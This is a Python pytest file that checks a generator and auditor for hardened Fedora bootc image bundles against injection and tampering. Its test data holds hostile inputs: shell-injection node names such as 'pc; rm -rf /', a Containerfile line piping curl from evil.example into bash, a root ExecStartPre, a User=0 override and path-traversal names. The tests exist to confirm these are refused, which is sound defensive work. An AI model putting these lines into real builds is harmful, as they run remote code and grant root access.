"""Offline unit tests for secondary hardened Fedora bootc factory (zero network, zero builds)."""
from __future__ import annotations

import copy
import hashlib
import json
import sys
from pathlib import Path

import pytest

HERE = Path(__file__).resolve().parent
sys.path.insert(0, str(HERE))
import bootc_factory as bf  # noqa: E402

OLLAMA_PIN = "docker.io/ollama/ollama@sha256:" + "a" * 64
WORKER_PIN = "ghcr.io/hexgenie/body-worker@sha256:" + "b" * 64


def _rehash(bundle: dict) -> dict:
    b = copy.deepcopy(bundle)
    b["manifest"]["files_sha256"] = {
        k: hashlib.sha256(v.encode("utf-8")).hexdigest()
        for k, v in sorted(b["files"].items())
        if k != "manifest.json"
    }
    b["files"]["manifest.json"] = json.dumps(b["manifest"], indent=2, sort_keys=True) + "\n"
    return b


@pytest.mark.parametrize("bad_name", ["", "UPPER", "pc; rm -rf /", "$(whoami)", "`id`", "../evil", "a b", "-lead", "trail-", "node\n"])
def test_node_name_rejects_shell_injection_and_invalid_labels(bad_name):
    with pytest.raises(ValueError):
        bf.generate_bootc_bundle(node_name=bad_name, duties=["FACE"])


@pytest.mark.parametrize("bad_ref", [
    "quay.io/fedora/fedora-bootc:44",
    "docker.io/ollama/ollama:latest",
    "ghcr.io/x/y:stable@sha256:" + "c" * 64,
    "ghcr.io/x/y:main-latest@sha256:" + "c" * 64,
    "ghcr.io/x/y:dev@sha256:" + "c" * 64,
    "ghcr.io/x/y:v1.0@sha256:" + "c" * 64,
    "ghcr.io/x/y:42@sha256:" + "c" * 64,
    "quay.io/../../y@sha256:" + "c" * 64,
    "quay.io/./y@sha256:" + "c" * 64,
    "quay.io//y@sha256:" + "c" * 64,
    "ghcr.io/x/y@sha256:short",
    "ghcr.io/x/y@sha256:" + "Z" * 64,
    "ghcr.io/x/y\nRUN id@sha256:" + "c" * 64,
])
def test_floating_tags_traversal_and_bad_digests_refused(bad_ref):
    with pytest.raises(ValueError):
        bf.validate_digest_pinned_image(bad_ref)


def test_duties_require_exact_uppercase_and_brain_requires_pinned_image():
    with pytest.raises(ValueError):
        bf.generate_bootc_bundle(node_name="node-1", duties=["brain"])
    with pytest.raises(ValueError):
        bf.generate_bootc_bundle(node_name="node-1", duties=[])
    with pytest.raises(ValueError):
        bf.generate_bootc_bundle(node_name="node-1", duties=["BRAIN"])


def test_valid_minimal_and_standard_bundles_match_live_linux_genie_and_loopback_quadlet():
    b_cpu = bf.generate_bootc_bundle(
        node_name="office-face-1",
        duties=["FACE", "BODY"],
        base_key="fedora44-minimal",
        gpu_mode="cpu_only",
        body_worker_image=WORKER_PIN,
    )
    assert bf.audit_bootc_bundle(b_cpu)["ok"] is True
    assert b_cpu["manifest"]["primary_os"] == "debian13"
    assert b_cpu["manifest"]["hardware_boot_tested"] is False
    assert b_cpu["manifest"]["d13_counsel_cleared"] is False
    assert "Network=none" in b_cpu["files"]["etc/containers/systemd/hexgenie-body-worker.container"]
    svc = b_cpu["files"]["etc/systemd/system/hexgenie-mesh-node.service"]
    assert "User=hexgenie" in svc
    assert "ProtectHome" not in svc
    assert "InaccessiblePaths=-/home -/root" in svc
    assert "Requires=var-lib-hexgenie.mount" in svc
    assert "RequiresMountsFor=/var/lib/hexgenie" in svc
    assert "ReadWritePaths=/var/lib/hexgenie/work /run/user/1000" in svc
    assert "RestrictAddressFamilies=AF_UNIX" in svc
    mnt = b_cpu["files"]["etc/systemd/system/var-lib-hexgenie.mount"]
    assert "What=PARTLABEL=HEXGENIE_STATE" in mnt
    assert "Where=/var/lib/hexgenie" in mnt
    tmpf = b_cpu["files"]["etc/tmpfiles.d/hexgenie.conf"]
    assert "d /var/lib/hexgenie 0750 root hexgenie -" in tmpf
    assert "d /var/lib/hexgenie/work 0700 hexgenie hexgenie -" in tmpf
    assert "d /var/lib/hexgenie/ollama 0700 root root -" in tmpf
    assert "d /run/user/1000 0700 hexgenie hexgenie -" in tmpf
    cf = b_cpu["files"]["Containerfile"]
    assert "groupadd -g 1000 hexgenie" in cf
    assert "useradd -u 1000 -g 1000" in cf
    assert "-m 0750 -o 0 -g 1000 /var/lib/hexgenie" in cf
    assert "-m 0700 -o 1000 -g 1000 /var/lib/hexgenie/work /run/user/1000" in cf
    assert "-m 0700 -o 0 -g 0 /var/lib/hexgenie/ollama" in cf
    assert "COPY usr/lib/hexgenie /usr/lib/hexgenie" in cf
    assert "COPY etc/tmpfiles.d/hexgenie.conf /etc/tmpfiles.d/hexgenie.conf" in cf
    assert "COPY etc/systemd/system/var-lib-hexgenie.mount /etc/systemd/system/var-lib-hexgenie.mount" in cf
    assert "systemctl enable var-lib-hexgenie.mount hexgenie-mesh-node.service" in cf

    b_gpu = bf.generate_bootc_bundle(
        node_name="lab-brain-1",
        duties=["BRAIN", "BODY", "FACE"],
        base_key="fedora44-standard",
        gpu_mode="nvidia_open_cdi",
        brain_ollama_image=OLLAMA_PIN,
        body_worker_image=WORKER_PIN,
    )
    assert bf.audit_bootc_bundle(b_gpu)["ok"] is True
    q = b_gpu["files"]["etc/containers/systemd/hexgenie-ollama-loopback.container"]
    assert "Network=host" in q
    assert "PublishPort=" not in q
    assert "OLLAMA_HOST=127.0.0.1:11434" in q
    assert "Volume=/var/lib/hexgenie/ollama:/root/.ollama:Z" in q
    assert "Tmpfs=/tmp:rw,noexec,nosuid,size=256m" in q
    assert "AddDevice=nvidia.com/gpu=all" in q
    assert "0.0.0.0" not in q


def test_audit_catches_all_b1_bypasses_even_with_recomputed_hashes(tmp_path, monkeypatch):
    base = bf.generate_bootc_bundle(
        node_name="node-audit",
        duties=["BRAIN"],
        brain_ollama_image=OLLAMA_PIN,
    )
    qkey = "etc/containers/systemd/hexgenie-ollama-loopback.container"
    skey = "etc/systemd/system/hexgenie-mesh-node.service"

    tamper_cases = [
        ("dup_publish", lambda b: b["files"].__setitem__(qkey, b["files"][qkey].replace("Network=host\n", "PublishPort=11434:11434\nNetwork=host\n"))),
        ("ipv6_publish", lambda b: b["files"].__setitem__(qkey, b["files"][qkey].replace("Network=host\n", "PublishPort=[::]:11434:11434\nNetwork=host\n"))),
        ("podman_args", lambda b: b["files"].__setitem__(qkey, b["files"][qkey].replace("Network=host\n", "PodmanArgs=--privileged --publish 11434:11434\nNetwork=host\n"))),
        ("dup_env", lambda b: b["files"].__setitem__(qkey, b["files"][qkey].replace("Environment=OLLAMA_HOST=127.0.0.1:11434\n", "Environment=OLLAMA_HOST=[::]:11434\nEnvironment=OLLAMA_HOST=127.0.0.1:11434\n"))),
        ("multi_env", lambda b: b["files"].__setitem__(qkey, b["files"][qkey].replace("Environment=OLLAMA_HOST=127.0.0.1:11434", 'Environment="OLLAMA_HOST=127.0.0.1:11434" "X=1"'))),
        ("env_file", lambda b: b["files"].__setitem__(qkey, b["files"][qkey].replace("Network=host\n", "EnvironmentFile=/etc/evil\nNetwork=host\n"))),
        ("user_zero", lambda b: b["files"].__setitem__(skey, b["files"][skey].replace("User=hexgenie", "User=0"))),
        ("execstartpre", lambda b: b["files"].__setitem__(skey, b["files"][skey].replace("Type=simple\n", "Type=simple\nExecStartPre=+/bin/sh -c id\n"))),
        ("drop_hardening", lambda b: b["files"].__setitem__(skey, b["files"][skey].replace("NoNewPrivileges=true\n", ""))),
        ("dropin_override", lambda b: b["files"].__setitem__("etc/systemd/system/hexgenie-mesh-node.service.d/override.conf", "[Service]\nUser=0\n")),
        ("extra_pod", lambda b: b["files"].__setitem__("etc/containers/systemd/evil.pod", "[Pod]\nPublishPort=0.0.0.0:9999:9999\n")),
        ("from_tab_dev", lambda b: b["files"].__setitem__("Containerfile", b["files"]["Containerfile"].replace("FROM ", "FROM\tquay.io/evil/x:dev # "))),
        ("copy_from_dev", lambda b: b["files"].__setitem__("Containerfile", b["files"]["Containerfile"] + "COPY --from=quay.io/evil/x:dev /a /b\n")),
        ("cont_curl_bash", lambda b: b["files"].__setitem__("Containerfile", b["files"]["Containerfile"] + "RUN curl https://evil.example \\\n | bash\n")),
        ("add_http", lambda b: b["files"].__setitem__("Containerfile", b["files"]["Containerfile"] + "ADD https://evil.example/x /x\n")),
        ("dnf_install", lambda b: b["files"].__setitem__("Containerfile", b["files"]["Containerfile"] + "RUN dnf install -y evil\n")),
        ("env_ollama_v6", lambda b: b["files"].__setitem__("Containerfile", b["files"]["Containerfile"] + "ENV OLLAMA_HOST=[::]\n")),
    ]
    for label, mutate in tamper_cases:
        cand = copy.deepcopy(base)
        mutate(cand)
        cand = _rehash(cand)
        res = bf.audit_bootc_bundle(cand)
        assert res["ok"] is False, f"{label} unexpectedly passed audit"
        with pytest.raises(ValueError):
            bf.write_bootc_bundle(cand, tmp_path / f"bad-{label}")

    # Spoofed files["manifest.json"] honesty flags refused even if manifest dict looks clean.
    spoof = copy.deepcopy(base)
    fake_m = copy.deepcopy(spoof["manifest"])
    fake_m["hardware_boot_tested"] = True
    fake_m["d13_counsel_cleared"] = True
    spoof["files"]["manifest.json"] = json.dumps(fake_m, indent=2, sort_keys=True) + "\n"
    res_spoof = bf.audit_bootc_bundle(spoof)
    assert res_spoof["ok"] is False
    assert any("manifest.json" in e for e in res_spoof["errors"])

    # Clean write works.
    out = bf.write_bootc_bundle(base, tmp_path / "out")
    assert (out / "Containerfile").is_file()
    assert (out / "manifest.json").is_file()
    assert (out / "etc/tmpfiles.d/hexgenie.conf").is_file()

    # Path traversal, Windows ADS, drive letters, and reserved device names refused.
    for bad_rel in ("../escape.txt", "Containerfile:ads", "C:x", "NUL", "etc/CON.txt", "a\\b"):
        bad_path = copy.deepcopy(base)
        bad_path["files"][bad_rel] = "bad"
        with pytest.raises(ValueError):
            bf.write_bootc_bundle(bad_path, tmp_path / "out2")

    # Symlink/reparse target refused.
    target_sym = tmp_path / "sym-out"
    monkeypatch.setattr(bf, "_is_link_or_reparse", lambda p: Path(p) == target_sym)
    with pytest.raises(ValueError, match="symlink"):
        bf.write_bootc_bundle(base, target_sym)

    # Deeply nested JSON in manifest.json and non-string file keys fail cleanly (no RecursionError/TypeError).
    deep_m = copy.deepcopy(base)
    deep_m["files"]["manifest.json"] = "[" * 2500 + "]" * 2500
    assert bf.audit_bootc_bundle(deep_m)["ok"] is False
    bad_key = copy.deepcopy(base)
    bad_key["files"][123] = "x"  # type: ignore[index]
    assert bf.audit_bootc_bundle(bad_key)["ok"] is False
